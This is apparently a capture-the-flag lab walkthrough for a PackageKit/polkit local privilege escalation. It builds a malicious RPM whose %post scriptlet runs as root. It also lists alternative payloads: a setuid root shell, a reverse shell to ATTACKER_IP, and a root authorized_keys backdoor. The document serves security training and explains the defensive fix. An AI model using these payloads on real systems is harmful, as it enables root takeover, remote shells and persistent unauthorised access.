# Pack2TheRoot Lab — Full Walkthrough

> **Spoiler warning.** The flag and full exploitation path are below.
> Close this file and try the challenge yourself first — or at least
> work through [HINTS.md](HINTS.md).

---

## Recon

```bash
ssh labuser@localhost -p 2222   # password: labuser
id                              # uid=1000(labuser) ...
pkcon --version                 # 1.2.8 (inside the affected range)
ls /etc/polkit-1/rules.d/
```

You find `10-pack2theroot-lab-misconfig.rules`. It contains:

```js
polkit.addRule(function(action, subject) {
    if (action.id === "org.freedesktop.packagekit.package-install-untrusted") {
        return polkit.Result.YES;
    }
    ...
});
```

Translation: the `package-install-untrusted` action is granted
unconditionally for every caller. That is the misconfiguration.

## Verifying the primitive

A quick, reversible test: try `pkcon install-local` with any RPM
(even a bogus path). If polkit is misconfigured, you get a PackageKit
error about the file, not an authentication error.

```bash
pkcon --noninteractive install-local --allow-untrusted /tmp/does-not-exist.rpm
# Error: could not open /tmp/does-not-exist.rpm
# (no auth prompt → permissive rule is active)
```

## Weaponisation — malicious RPM with a `%post` scriptlet

```bash
# 1. Set up a minimal rpmbuild tree.
rpmdev-setuptree

# 2. Write the SPEC file.
cat > ~/rpmbuild/SPECS/pwn.spec <<'SPEC'
Name:           pwn
Version:        1.0
Release:        1
Summary:        Pack2TheRoot lab PoC — permissive polkit primitive
License:        CC0
BuildArch:      noarch

%description
Harmless demo RPM with a %post scriptlet that demonstrates root code
execution via pkcon install-local on a misconfigured PackageKit host.

%files

%post
cp /root/flag.txt /tmp/flag.txt
chmod 0644 /tmp/flag.txt
SPEC

# 3. Build the RPM (noarch, no payload).
rpmbuild -bb ~/rpmbuild/SPECS/pwn.spec

# 4. Install via PackageKit — no auth prompt because of the permissive rule.
pkcon --noninteractive install-local --allow-untrusted \
    ~/rpmbuild/RPMS/noarch/pwn-1.0-1.noarch.rpm

# 5. Read the flag.
cat /tmp/flag.txt
```

Expected output:

```
PACK2THEROOT{pkcon_install_untrusted_without_auth_is_rce_as_root}
```

## Alternative payloads

Any of these in the `%post` block would also work; pick whichever
matches your training goal:

```spec
# setuid root shell
%post
cp /bin/bash /usr/local/bin/rootbash
chmod 4755 /usr/local/bin/rootbash
```

```spec
# reverse shell (on an attacker-controlled listener)
%post
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' &
```

```spec
# persistent backdoor via authorized_keys
%post
mkdir -p /root/.ssh
echo "ssh-ed25519 AAAA... attacker@pack2theroot" >> /root/.ssh/authorized_keys
```

Stick to the flag-copying variant for the lab; the others are left for
your own authorised engagements.

## Why this maps to Pack2TheRoot

The real CVE-2026-41651 primitive is different in its root cause (still
embargoed), but the **defensive mental model** is identical:

- PackageKit exposes privileged operations over D-Bus.
- polkit is the only thing between an unprivileged caller and root.
- Any weakening of polkit's authorisation — whether by misconfiguration
  (this lab) or by a logic flaw in PackageKit itself (the actual CVE) —
  yields the same outcome: **arbitrary code execution as root from an
  unprivileged session**.

The fix the patched container applies — an explicit polkit rule
requiring admin auth for every `org.freedesktop.packagekit.*` action —
closes both classes of issue. On a real host, always pair the vendor
patch with a polkit review: defence in depth matters for daemons that
run as root.

## Contrasting against the patched container

Repeat the same steps against `ssh -p 2223`:

```bash
pkcon --noninteractive install-local --allow-untrusted pwn-1.0-1.noarch.rpm
# → authentication required → access denied
```

The malicious RPM never runs its `%post` block, and the flag stays at
mode `0400 root:root`.
